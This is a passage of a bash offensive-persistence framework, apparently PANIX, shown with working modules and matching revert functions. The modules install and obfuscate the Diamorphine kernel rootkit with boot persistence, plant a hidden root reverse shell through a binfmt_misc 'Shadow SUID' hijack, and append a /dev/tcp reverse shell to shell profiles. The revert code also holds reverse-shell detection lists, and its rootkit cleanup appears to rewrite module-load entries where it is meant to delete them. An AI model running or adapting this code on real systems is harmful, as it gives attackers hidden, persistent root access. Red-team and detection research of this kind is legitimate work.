				kill_processes "nc.traditional -e /bin/sh"
				kill_processes "nc -e /bin/sh"
				;;
			node)
				kill_processes "node -e"
				;;
			openssl)
				kill_processes "openssl s_client"
				;;
			perl)
				kill_processes "perl -e"
				;;
			php)
				kill_processes "php -r"
				;;
			python)
				kill_processes "python -c"
				;;
			python3)
				kill_processes "python3 -c"
				;;
			ruby)
				kill_processes "ruby -rsocket -e"
				;;
			sh-udp)
				kill_processes "sh -i >& /dev/udp"
				;;
			socat)
				kill_processes "socat tcp-connect"
				;;
			telnet)
				kill_processes "telnet"
				;;
			*)
				# Do nothing for unrecognized mechanisms
				;;
		esac
	done

	return 0
}

# Module: setup_rootkit.sh
setup_rootkit() {
	# References:
	# Diamorphine Rootkit: https://github.com/m0nad/Diamorphine
	# Inspiration: https://github.com/MatheuZSecurity/D3m0n1z3dShell/blob/main/scripts/implant_rootkit.sh
	# Inspiration: https://github.com/Trevohack/DynastyPersist/blob/main/src/dynasty.sh#L194

	local rk_path="/dev/shm/.rk"
	local tmp_path="/tmp"
	local zip_url="https://github.com/Aegrah/Diamorphine/releases/download/v1.0.0/diamorphine.zip"
	local tar_url="https://github.com/Aegrah/Diamorphine/releases/download/v1.0.0/diamorphine.tar"
	local clone_url="https://github.com/Aegrah/Diamorphine.git"
	local secret=""
	local identifier=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_rootkit() {
		echo "Usage: ./panix.sh --rootkit"
		echo "--examples                 Display command examples"
		echo "--secret <secret>          Specify the secret"
		echo "--identifier <identifier>  Specify the identifies"
		echo "--help|-h                  Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--secret )
				shift
				secret=$1
				;;
			--identifier )
				shift
				identifier=$1
				;;
			--examples )
				echo "Examples:"
				echo "sudo ./panix.sh --rootkit --secret \"P4N1X\" --identifier \"panix\""
				exit 0
				;;
			--help|-h)
				usage_rootkit
				exit 0
				;;
			* )
				echo "Invalid option for --rootkit: $1"
				echo "Try './panix.sh --rootkit --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $secret || -z $identifier ]]; then
		echo "Error: --secret and --identifier must be specified."
		echo "Try './panix.sh --rootkit --help' for more information."
		exit 1
	fi

	if ! command -v make &> /dev/null; then
		echo "Error: 'make' is not installed. Please install 'make' or 'build-essential' to use this mechanism."
		echo "For Debian/Ubuntu: sudo apt install build-essential"
		echo "For Fedora/RHEL/CentOS: sudo dnf/yum install make"
		exit 1
	fi

	if ! command -v gcc &> /dev/null; then
		echo "Error: 'gcc' is not installed. Please install 'gcc' to use this mechanism."
		echo "For Debian/Ubuntu: sudo apt install gcc"
		echo "For Fedora/RHEL/CentOS: sudo dnf/yum install gcc"
		exit 1
	fi

	KERNEL_HEADERS="/lib/modules/$(uname -r)/build"
	RESOLVED_HEADERS=$(readlink -f "$KERNEL_HEADERS")

	if [ ! -d "$RESOLVED_HEADERS" ]; then
		echo "Kernel headers not found. Please install the kernel headers for your system."
		echo "For Debian/Ubuntu: sudo apt install linux-headers-\$(uname -r)"
		echo "For Fedora/RHEL/CentOS: sudo dnf/yum install kernel-devel"
		exit 1
	fi

	echo "[!] There are known issues with the Diamorphine rootkit for Ubuntu 22.04."
	echo "[!] This module is tested on Debian 11, 12, RHEL 9, CentOS Stream 9 and CentOS 7."
	echo "[!] I cannot guarantee that it will work on other distributions."
	sleep 5

	mkdir -p $rk_path

	# Check if wget or curl is installed
	if command -v wget >/dev/null 2>&1; then
		downloader="wget"
	elif command -v curl >/dev/null 2>&1; then
		downloader="curl"
	else
		echo "Error: Neither 'wget' nor 'curl' is installed. Please install one of them to proceed."
		exit 1
	fi

	# Function to download files using the available downloader
	download_file() {
		local url="$1"
		local output="$2"
		if [ "$downloader" = "wget" ]; then
			wget -O "$output" "$url"
		else
			curl -L -o "$output" "$url"
		fi
	}

	# Check for zip/unzip
	if command -v zip >/dev/null 2>&1 && command -v unzip >/dev/null 2>&1; then
		echo "zip/unzip is available. Downloading diamorphine.zip..."
		download_file "${zip_url}" "${tmp_path}/diamorphine.zip"
		unzip "${tmp_path}/diamorphine.zip" -d "${tmp_path}/diamorphine"
		mv ${tmp_path}/diamorphine/Diamorphine-master/* "${rk_path}/"

	# Check for tar
	elif command -v tar >/dev/null 2>&1; then
		echo "tar is available. Downloading diamorphine.tar..."
		download_file "${tar_url}" "${tmp_path}/diamorphine.tar"
		tar -xf "${tmp_path}/diamorphine.tar" -C "${rk_path}/" --strip-components=1

	# Check for git
	elif command -v git >/dev/null 2>&1; then
		echo "git is available. Cloning diamorphine.git..."
		git clone "${clone_url}" "${tmp_path}/diamorphine"
		mv ${tmp_path}/diamorphine/* "${rk_path}/"
	# If none are available
	else
		echo "Error: None of unzip, tar, or git is installed. Please install one of them to proceed, or download Diamorphine manually."
		exit 1
	fi

	# Obfuscate most obvious strings
	# Files
	mv ${rk_path}/diamorphine.c ${rk_path}/${identifier}.c
	mv ${rk_path}/diamorphine.h ${rk_path}/${identifier}.h
	
	# Module Information
	sed -i s/m0nad/${identifier}/g ${rk_path}/${identifier}.c
	sed -i -E "s/(MODULE_DESCRIPTION\\(\")[^\"]*(\"\\);)/\1${identifier}\2/" "${rk_path}/${identifier}.c"

	# Strings
	sed -i s/diamorphine_secret/${secret}/g ${rk_path}/${identifier}.h
	sed -i s/diamorphine/${identifier}/g ${rk_path}/${identifier}.h
	sed -i s/diamorphine.h/${identifier}.h/g ${rk_path}/${identifier}.c
	sed -i s/diamorphine_init/${identifier}_init/g ${rk_path}/${identifier}.c
	sed -i s/diamorphine_cleanup/${identifier}_cleanup/g ${rk_path}/${identifier}.c
	sed -i s/diamorphine.o/${identifier}.o/g ${rk_path}/Makefile
	
	# Original functions
	sed -i s/orig_getdents64/${identifier}_orig_getdents64/g ${rk_path}/${identifier}.c
	sed -i s/orig_getdents/${identifier}_orig_getdents/g ${rk_path}/${identifier}.c
	sed -i s/orig_kill/${identifier}_orig_kill/g ${rk_path}/${identifier}.c
	
	# Hooks
	sed -i s/module_hide/${identifier}_module_hide/g ${rk_path}/${identifier}.c
	sed -i s/module_hidden/${identifier}_module_hidden/g ${rk_path}/${identifier}.c
	sed -i s/is_invisible/${identifier}_invisible/g ${rk_path}/${identifier}.c
	sed -i s/hacked_getdents64/${identifier}_getdents64/g ${rk_path}/${identifier}.c
	sed -i s/hacked_getdents/${identifier}_getdents/g ${rk_path}/${identifier}.c
	sed -i s/hacked_kill/${identifier}_kill/g ${rk_path}/${identifier}.c
	sed -i s/give_root/${identifier}_give_root/g ${rk_path}/${identifier}.c
	sed -i s/is_invisible/${identifier}_is_invisible/g ${rk_path}/${identifier}.c

	# Compile, load and clean
	make -C ${rk_path}

	if [ $? -ne 0 ]; then
		echo "Error: Failed to compile the rootkit."
		exit 1
	fi

	if ! command -v insmod &> /dev/null; then
		/sbin/insmod ${rk_path}/${identifier}.ko
	else
		insmod ${rk_path}/${identifier}.ko
	fi

	if [ $? -ne 0 ]; then
		echo "Error: Failed to load the rootkit."
		exit 1
	fi

	make -C ${rk_path} clean
	touch ${rk_path}/restore_${identifier}.ko

	# Add kernel module to /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d/
	echo "[+] Adding kernel module to /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d..."

	if [ -d "/etc/modules-load.d" ]; then
		echo "${identifier}" > /etc/modules-load.d/${identifier}.conf
	fi

	if [ -d "/usr/lib/modules-load.d" ]; then
		echo "${identifier}" > /usr/lib/modules-load.d/${identifier}.conf
	fi

	if [ -f "/etc/modules" ]; then
		if ! grep -q "^${identifier}$" /etc/modules; then
			echo "${identifier}" >> /etc/modules
		fi
	fi

	echo "[+] Diamorphine rootkit has been installed."
	echo "[+] The secret is: ${secret}"
	echo "[+] The identifier is: ${identifier}"

	echo "[+] kill -31 pid: hide/unhide any process;"
	echo "[+] kill -63 pid: turns the module (in)visible;"
	echo "[+] kill -64 pid: become root;"
	echo "[+] Any file starting with ${secret} is hidden."
	echo "[+] Source: https://github.com/m0nad/Diamorphine"
}

# Revert Module: revert_rootkit.sh
revert_rootkit() {
	usage_revert_rootkit() {
		echo "Usage: ./panix.sh --revert rootkit"
		echo "Reverts any changes made by the setup_rootkit module."
	}

	# Ensure the function is run as root
	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Function to remove a file if it exists
	remove_file() {
		local file_path="$1"
		if [[ -f "$file_path" ]]; then
			rm -f "$file_path"
			echo "[+] Removed file: $file_path"
		else
			echo "[-] File not found: $file_path"
		fi
	}

	# Function to remove a directory if it exists
	remove_directory() {
		local dir_path="$1"
		if [[ -d "$dir_path" ]]; then
			rm -rf "$dir_path"
			echo "[+] Removed directory: $dir_path"
		else
			echo "[-] Directory not found: $dir_path"
		fi
	}

	# Function to send kill -63 0 to unload the module
	unload_module_signal() {
		echo "[+] Sending 'kill -63 0' to unload the rootkit module..."
		kill -63 0
		if [[ $? -ne 0 ]]; then
			echo "[-] Failed to send signal to unload the rootkit module."
			echo "You may need to unload it manually."
		else
			echo "[+] Signal sent successfully."
		fi
	}

	# Function to unload a kernel module
	unload_kernel_module() {
		local module_name="$1"
		if /sbin/lsmod | grep -q "^${module_name}\b"; then
			echo "[+] Unloading kernel module: $module_name"
			/sbin/rmmod -f "$module_name"
			if [[ $? -eq 0 ]]; then
				echo "[+] Kernel module '$module_name' unloaded successfully."
			else
				echo "[-] Failed to unload kernel module '$module_name'."
			fi
		else
			echo "[-] Kernel module '$module_name' is not loaded."
		fi
	}

	rk_path="/dev/shm/.rk"
	if [[ -d "$rk_path" ]]; then

		# Step 1: Send kill -63 0 signal to prepare unloading
		unload_module_signal

		# Step 2: Identify and unload kernel modules
		echo "[+] Identifying loaded rootkit kernel modules in $rk_path..."

		# Find rootkit name
		rk_name=/dev/shm/.rk/restore_*.ko
		rk_name=$(echo $rk_name | sed 's/restore_//g')
		rk_name=$(basename $rk_name .ko)

		# If rootkit was found, unload it, else, return
		if [[ -z "$rk_name" ]]; then
			echo "[-] Rootkit not found."
		else
			echo "[+] Unloading rootkit $rk_name..."
			unload_kernel_module "$rk_name"
			if [[ $? -eq 0 ]]; then
				echo "[+] Rootkit $rk_name unloaded successfully."
			else
				echo "[-] Failed to unload rootkit $rk_name."
			fi
		fi
	else
		echo "[-] Rootkit directory '$rk_path' not found. Skipping module unloading."
	fi

	# Step 3: Remove kernel module files
	if [[ -d "$rk_path" ]]; then
		echo "[+] Removing kernel module files from $rk_path..."
		for ko_file in "$rk_path"/*.ko; do
			if [[ -f "$ko_file" ]]; then
				remove_file "$ko_file"
			fi
		done
	fi

	# Remove the module from /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d/
	echo "[+] Removing rootkit module from /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d/..."
	if [ -d "/etc/modules-load.d" ]; then
		echo "${rk_name}" > /etc/modules-load.d/${rk_name}.conf
	fi

	if [ -d "/usr/lib/modules-load.d" ]; then
		echo "${rk_name}" > /usr/lib/modules-load.d/${rk_name}.conf
	fi

	if [ -f "/etc/modules" ]; then
		if grep -q "^${rk_name}$" /etc/modules; then
			sed -i "/^${rk_name}$/d" /etc/modules
		fi
	fi

	echo "[+] Rootkit module removed from /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d/"

	# Step 4: Remove /dev/shm/.rk directory
	remove_directory "$rk_path"

	# Step 5: Remove downloaded files in /tmp
	echo "[+] Removing downloaded files in /tmp..."
	remove_directory "/tmp/diamorphine"
	remove_file "/tmp/diamorphine.zip"
	remove_file "/tmp/diamorphine.tar"
	remove_directory "/tmp/Diamorphine.git"

	# Step 6: Reload kernel modules to ensure no remnants remain
	echo "[+] Reloading kernel modules..."
	/sbin/depmod -a
	if [[ $? -eq 0 ]]; then
		echo "[+] Kernel modules reloaded successfully."
	else
		echo "[-] Failed to reload kernel modules."
	fi

	return 0
}

# Module: setup_shadow_suid.sh
setup_shadow_suid() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local target=""

	# Reference: https://www.sentinelone.com/blog/shadow-suid-for-privilege-persistence-part-1/
	# Reference: https://www.sentinelone.com/blog/shadow-suid-privilege-persistence-part-2/
	# Reference: https://dfir.ch/posts/today_i_learned_binfmt_misc/
	#
	# Shadow SUID abuses the Linux kernel's binfmt_misc mechanism to inherit
	# SUID credentials without the interpreter binary itself having the SUID
	# bit set. This makes the persistence invisible to standard SUID scans
	# such as: find / -perm -4000
	#
	# How it works:
	# 1. A binfmt_misc rule is registered that matches a rarely-used SUID
	#    binary (e.g. chfn) by its first 30 magic bytes.
	# 2. The rule specifies our compiled interpreter and the C (credentials) flag.
	# 3. When anyone executes the target SUID binary, the kernel invokes our
	#    interpreter WITH the SUID privileges of the target binary.
	# 4. Our interpreter runs the payload with root credentials.
	# 5. The interpreter does NOT have the SUID bit — invisible to find -perm.
	#
	# IMPORTANT: The interpreter MUST be a compiled binary (not a script).
	# A bash script interpreter fails because the kernel cannot reliably
	# chain binfmt_misc → shebang → ELF loading for the interpreter.

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_shadow_suid() {
		echo "Usage: ./panix.sh --shadow-suid [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --target <binary>                  Specify SUID binary to target (optional, default: chfn)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --target <binary>                  Specify SUID binary to target (optional, default: chfn)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--target )
				shift
				target="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --shadow-suid --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (with specific target):"
				echo "sudo ./panix.sh --shadow-suid --default --ip 10.10.10.10 --port 1337 --target /usr/bin/chfn"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --shadow-suid --custom --payload 'nohup setsid bash -p -c \"bash -p -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &'"
				exit 0
				;;
			--help|-h )
				usage_shadow_suid
				exit 0
				;;
			* )
				echo "Invalid option for --shadow-suid: $1"
				echo "Try './panix.sh --shadow-suid --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate that exactly one of --default or --custom is provided.
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --shadow-suid --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --shadow-suid --help' for more information."
		exit 1
	fi

	# For --default, require --ip and --port.
	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --shadow-suid --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -p -c 'bash -p -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	# For --custom, require --payload.
	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --shadow-suid --help' for more information."
			exit 1
		fi
	fi

	# ================================================================
	# Step 1: Ensure gcc/cc is available (needed to compile interpreter)
	# ================================================================

	local compiler=""
	if command -v gcc &>/dev/null; then
		compiler="gcc"
	elif command -v cc &>/dev/null; then
		compiler="cc"
	else
		echo "Error: 'gcc' or 'cc' is required to compile the interpreter binary."
		echo "Install with: apt install gcc (Debian/Ubuntu) or yum install gcc (RHEL/CentOS)"
		exit 1
	fi

	echo "[+] Compiler found: $compiler"

	# ================================================================
	# Step 2: Ensure binfmt_misc kernel module is available and mounted
	# ================================================================

	if ! lsmod 2>/dev/null | grep -q binfmt_misc; then
		echo "[*] Loading binfmt_misc kernel module..."
		modprobe binfmt_misc 2>/dev/null
		if [[ $? -ne 0 ]]; then
			echo "Error: Failed to load binfmt_misc kernel module."
			echo "Ensure CONFIG_BINFMT_MISC is enabled in your kernel configuration."
			exit 1
		fi
		echo "[+] binfmt_misc kernel module loaded."
	fi

	if ! mount 2>/dev/null | grep -q "binfmt_misc"; then
		echo "[*] Mounting binfmt_misc filesystem..."
		mount -t binfmt_misc none /proc/sys/fs/binfmt_misc 2>/dev/null
		if [[ $? -ne 0 ]]; then
			echo "Error: Failed to mount binfmt_misc filesystem."
			exit 1
		fi
		echo "[+] binfmt_misc filesystem mounted."
	fi

	if [[ ! -f /proc/sys/fs/binfmt_misc/register ]]; then
		echo "Error: /proc/sys/fs/binfmt_misc/register not found."
		echo "binfmt_misc may not be properly configured on this system."
		exit 1
	fi

	echo "[+] binfmt_misc is available and mounted."

	# ================================================================
	# Step 3: Find a suitable SUID binary to target
	# ================================================================
	# Default to chfn — a rarely-used legacy command, so hijacking it
	# won't break normal system operation. (Per dfir.ch recommendation)

	local target_binary=""

	if [[ -n "$target" ]]; then
		if [[ ! -f "$target" ]]; then
			echo "Error: Target binary '$target' does not exist."
			exit 1
		fi
		if [[ ! -u "$target" ]]; then
			echo "Error: Target binary '$target' does not have the SUID bit set."
			exit 1
		fi
		target_binary=$(realpath "$target")
	else
		local candidates=(
			"/usr/bin/chfn"
			"/usr/bin/chsh"
			"/usr/bin/newgrp"
			"/usr/bin/gpasswd"
		)

		for candidate in "${candidates[@]}"; do
			if [[ -f "$candidate" && -u "$candidate" ]]; then
				target_binary="$candidate"
				break
			fi
		done

		if [[ -z "$target_binary" ]]; then
			echo "Error: No suitable SUID binary found on the system."
			echo "Checked: ${candidates[*]}"
			echo "Use --target to specify a SUID binary manually."
			exit 1
		fi
	fi

	echo "[*] Target SUID binary: $target_binary"

	# ================================================================
	# Step 4: Remove any existing PANIX binfmt_misc rule
	# ================================================================

	if [[ -f /proc/sys/fs/binfmt_misc/panix ]]; then
		echo "[*] Removing existing PANIX binfmt_misc rule..."
		echo -1 > /proc/sys/fs/binfmt_misc/panix 2>/dev/null
	fi

	# ================================================================
	# Step 5: Extract magic bytes from the target binary
	# ================================================================
	# Extract the first 30 bytes (one line of xxd -p output), matching
	# the approach from dfir.ch. These 30 bytes cover the ELF ident,
	# type, machine, version, and most of the entry point — enough to
	# uniquely identify this specific binary build.

	if ! command -v xxd &>/dev/null; then
		echo "Error: 'xxd' is required but was not found."
		echo "Install with: apt install xxd (Debian/Ubuntu) or yum install vim-common (RHEL/CentOS)"
		exit 1
	fi

	local magic
	magic=$(cat "$target_binary" | xxd -p | head -1 | sed 's/\(..\)/\\x\1/g')

	if [[ -z "$magic" ]]; then
		echo "Error: Failed to extract magic bytes from $target_binary."
		exit 1
	fi

	echo "[*] Extracted magic bytes from target binary."

	# ================================================================
	# Step 6: Compile the interpreter binary
	# ================================================================
	# The interpreter MUST be a compiled ELF binary — NOT a script.
	# A script interpreter fails because binfmt_misc cannot reliably
	# chain through shebang processing.
	#
	# The C binary:
	# 1. setresuid(0,0,0) — lock in root (inherited via binfmt C flag)
	# 2. system(payload)  — run the payload (reverse shell, etc.)
	# 3. return            — exit cleanly

	local interpreter_path="/usr/local/bin/panix-binfmt-interpreter"
	local c_source="/tmp/.panix_interp.c"

	# Base64-encode the payload to safely embed it in C source
	local encoded_payload
	encoded_payload=$(printf '%s' "$payload" | base64 -w0)

	# Write the C source
	cat > "$c_source" <<- 'CEOF'
	// PANIX Shadow SUID binfmt_misc interpreter
	// Reference: https://dfir.ch/posts/today_i_learned_binfmt_misc/
	#define _GNU_SOURCE
	#include <stdlib.h>
	#include <unistd.h>
	int main(void) {
	    setresuid(0, 0, 0);
	    setresgid(0, 0, 0);
	    system("echo PANIX_B64_PAYLOAD | base64 -d | bash");
	    return 0;
	}
	CEOF

	# Replace placeholder with actual base64-encoded payload
	sed -i "s|PANIX_B64_PAYLOAD|${encoded_payload}|" "$c_source"

	# Compile
	"$compiler" -o "$interpreter_path" "$c_source" 2>/dev/null
	if [[ $? -ne 0 ]]; then
		echo "Error: Failed to compile interpreter binary."
		rm -f "$c_source"
		exit 1
	fi

	chmod +x "$interpreter_path"
	rm -f "$c_source"
	echo "[+] Compiled interpreter binary: $interpreter_path"

	# ================================================================
	# Step 7: Register the binfmt_misc rule
	# ================================================================
	# Format: :name:type:offset:magic:mask:interpreter:flags
	# - No offset (:: = default 0)
	# - No mask  (:: = match all magic bytes exactly)
	# - C flag   (inherit SUID credentials from the matched binary)
	#
	# This matches the exact format from dfir.ch:
	#   echo ':name:M::\x7f\x45...::/path/to/interpreter:C' > register

	local reg_string=":panix:M::${magic}::${interpreter_path}:C"

	echo "[*] Registering binfmt_misc rule..."

	echo "$reg_string" > /proc/sys/fs/binfmt_misc/register

	if [[ $? -ne 0 ]]; then
		echo "Error: Failed to register binfmt_misc rule."
		echo ""
		echo "[*] Diagnostic information:"
		echo "[*] Existing binfmt_misc rules:"
		ls /proc/sys/fs/binfmt_misc/ 2>/dev/null | grep -v -E '^(register|status)$'
		echo ""
		echo "[*] Try a different target: sudo ./panix.sh --shadow-suid --default --ip <ip> --port <port> --target /usr/bin/chsh"
		exit 1
	fi

	echo "[+] Registered binfmt_misc rule with C (credentials) flag."

	# Verify registration
	if [[ -f /proc/sys/fs/binfmt_misc/panix ]]; then
		echo "[+] binfmt_misc rule 'panix' is active."
		cat /proc/sys/fs/binfmt_misc/panix
	else
		echo "[-] Warning: binfmt_misc rule 'panix' not found after registration."
	fi

	# ================================================================
	# Step 8: Persist across reboots via systemd-binfmt (/etc/binfmt.d/)
	# ================================================================

	local binfmt_conf=""
	if [[ -d /etc/binfmt.d ]]; then
		binfmt_conf="/etc/binfmt.d/panix.conf"
	elif [[ -d /usr/lib/binfmt.d ]]; then
		binfmt_conf="/usr/lib/binfmt.d/panix.conf"
	fi

	if [[ -n "$binfmt_conf" ]]; then
		printf '%s\n' "$reg_string" > "$binfmt_conf"
		echo "[+] Created persistent binfmt config: $binfmt_conf"
		echo "[*] systemd-binfmt will re-register the rule on next boot."
	else
		echo "[-] Warning: No binfmt.d directory found. Rule will not persist across reboots."
		echo "    Consider adding the registration to /etc/rc.local or a systemd unit."
	fi

	echo ""
	echo "[+] Shadow SUID persistence established!"
	echo "[*] Interpreter does NOT have the SUID bit (invisible to: find / -perm -4000)."
	echo "[*] Persistence triggers when anyone executes: $target_binary"
	echo "[*] The binfmt_misc C flag causes the interpreter to inherit SUID credentials."
}

# Revert Module: revert_shadow_suid.sh
revert_shadow_suid() {
	usage_revert_shadow_suid() {
		echo "Usage: ./panix.sh --revert shadow-suid"
		echo "Reverts any changes made by the setup_shadow_suid module."
	}

	# Ensure the function is run as root
	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0

	# ================================================================
	# Step 1: Remove the binfmt_misc rule from procfs
	# ================================================================

	if [[ -f /proc/sys/fs/binfmt_misc/panix ]]; then
		echo -1 > /proc/sys/fs/binfmt_misc/panix 2>/dev/null
		if [[ $? -eq 0 ]]; then
			echo "[+] Removed binfmt_misc rule 'panix' from procfs."
			found=1
		else
			echo "[-] Failed to remove binfmt_misc rule 'panix'."
		fi
	fi

	# ================================================================
	# Step 2: Remove the interpreter binary
	# ================================================================

	local interpreter_path="/usr/local/bin/panix-binfmt-interpreter"

	if [[ -f "$interpreter_path" ]]; then
		rm -f "$interpreter_path"
		echo "[+] Removed interpreter binary: $interpreter_path"
		found=1
	fi

	# Clean up any leftover C source from compilation
	if [[ -f /tmp/.panix_interp.c ]]; then
		rm -f /tmp/.panix_interp.c
		echo "[+] Removed leftover C source."
		found=1
	fi

	# ================================================================
	# Step 3: Remove persistent binfmt.d configuration files
	# ================================================================

	local binfmt_conf_dirs=(
		"/etc/binfmt.d"
		"/usr/lib/binfmt.d"
	)

	for conf_dir in "${binfmt_conf_dirs[@]}"; do
		local conf_file="${conf_dir}/panix.conf"
		if [[ -f "$conf_file" ]]; then
			rm -f "$conf_file"
			echo "[+] Removed binfmt config: $conf_file"
			found=1
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX Shadow SUID persistence artifacts found."
	else
		echo "[+] Shadow SUID persistence reverted."
	fi

	return 0
}

# Module: setup_shell_profile.sh
setup_shell_profile() {
	local profile_path=""
	local command=""
	local custom=0
	local default=0
	local ip=""
	local port=""

	usage_shell_profile() {
		echo "Usage: ./panix.sh --shell-profile [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default shell profile settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "--custom                     Use custom shell profile settings (make sure they are valid!)"
		echo "  --path <path>                Specify custom profile path"
		echo "  --command <command>          Specify custom persistence command (no validation)"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--path )
				shift
				profile_path=$1
				;;
			--command )
				shift
				command=$1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --shell-profile --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --shell-profile --custom --command \"(nohup bash -i > /dev/tcp/10.10.10.10/1337 0<&1 2>&1 &)\" --path \"/root/.bash_profile\""
				exit 0
				;;
			--help|-h)
				usage_shell_profile
				exit 0
				;;
			* )
				echo "Invalid option for --shell-profile: $1"
				echo "Try './panix.sh --shell-profile --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --shell-profile --help' for more information."
		exit 1
	elif [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --shell-profile --help' for more information."
			exit 1
		fi

		if check_root; then
			profile_path="/etc/profile"
		else
			local current_user=$(whoami)
			profile_path="/home/$current_user/.bash_profile"
		fi

		echo "(nohup bash -i > /dev/tcp/$ip/$port 0<&1 2>&1 &)" >> $profile_path
	elif [[ $custom -eq 1 ]]; then
		if [[ -z $profile_path || -z $command ]]; then
			echo "Error: --path and --command must be specified when using --custom."
			echo "Try './panix.sh --shell-profile --help' for more information."
			exit 1
		fi

		echo "$command" >> $profile_path
	else
		echo "Error: Either --default or --custom must be specified for --profile."
		echo "Try './panix.sh --shell-profile --help' for more information."
		exit 1
	fi

	echo "[+] Shell profile persistence established!"
}

# Revert Module: revert_shell_profile.sh
revert_shell_profile() {
	usage_revert_shell_profile() {
		echo "Usage: ./panix.sh --revert shell-profile"
		echo "Reverts any changes made by the setup_shell_profile module."
	}

	# Determine if the script is run as root
	if [[ "$(id -u)" -eq 0 ]]; then
		is_root=true
	else
		is_root=false
	fi

	# Function to backup a file if not already backed up
	backup_file() {
		local file_path="$1"
		if [[ -f "$file_path" && ! -f "${file_path}.backup" ]]; then
			cp "$file_path" "${file_path}.backup"
			echo "[+] Backup of $file_path created at ${file_path}.backup"
		elif [[ -f "$file_path" && -f "${file_path}.backup" ]]; then
			echo "[+] Backup of $file_path already exists at ${file_path}.backup"
		else
			echo "[-] File not found: $file_path. Skipping backup."
		fi
	}

	remove_lines_matching_pattern() {
		local pattern="$1"
		local file="$2"

		# Use '|' as the delimiter in sed to avoid conflict with '/'
		if grep -q "$pattern" "$file"; then
			sed -i "\|$pattern|d" "$file"
			echo "[+] Removed lines matching pattern: '$pattern' from $file"
		fi
	}

	# Define shell profile files to check
	system_shell_profiles=(
		"/etc/profile"
		"/etc/bash.bashrc"
		"/etc/zsh/zshrc"
		"/etc/profile.d/*.sh"
	)

	user_shell_profiles=(
		"$HOME/.bash_profile"
		"$HOME/.bashrc"
		"$HOME/.profile"
		"$HOME/.zshrc"
	)

	# Define malicious patterns indicative of a reverse shell
	malicious_patterns=(
		"nohup bash -i > /dev/tcp/"
		"setsid nohup bash -c 'bash -i >& /dev/tcp/"
		"bash -i >& /dev/tcp/"
		"bash -c 'sh -i >& /dev/tcp/"
		"bash -i > /dev/tcp/"
		"sh -i >& /dev/udp/"
		"bash -c 'bash -i >& /dev/tcp/"
		"bash -c 'sh -i >& /dev/udp/"
		"nohup setsid bash -c 'sh -i >& /dev/tcp/"
		"nohup setsid sh -c 'sh -i >& /dev/tcp/"
		"nohup setsid"
	)

	# Define system users to skip (modify this array if certain users should not be processed)
	system_users=("root" "daemon" "bin" "sys" "sync" "games" "man" "lp" "mail" "news" "uucp" "proxy" "www-data" "backup" "list" "irc" "gnats" "nobody" "systemd-network" "systemd-resolve" "syslog" "messagebus" "uuidd" "dnsmasq" "usbmux" "rtkit" "cups-pk-helper" "dnsmasq-dhcp" "sshd" "polkitd")

	# Function to check if a user is a system user
	is_system_user() {
		local user="$1"
		for sys_user in "${system_users[@]}"; do
			if [[ "$user" == "$sys_user" ]]; then
				return 0
			fi
		done
		return 1
	}

	# Function to process a single user's shell profiles
	process_user_shell_profiles() {
		local user_home="$1"
		local user_name="$2"

		echo "[+] Processing shell profiles for user '$user_name' at: $user_home"

		for profile in "${user_shell_profiles[@]}"; do
			# Replace $HOME with the actual user home directory
			local expanded_profile="${profile/#\$HOME/$user_home}"

			if [[ -f "$expanded_profile" ]]; then
				backup_file "$expanded_profile"
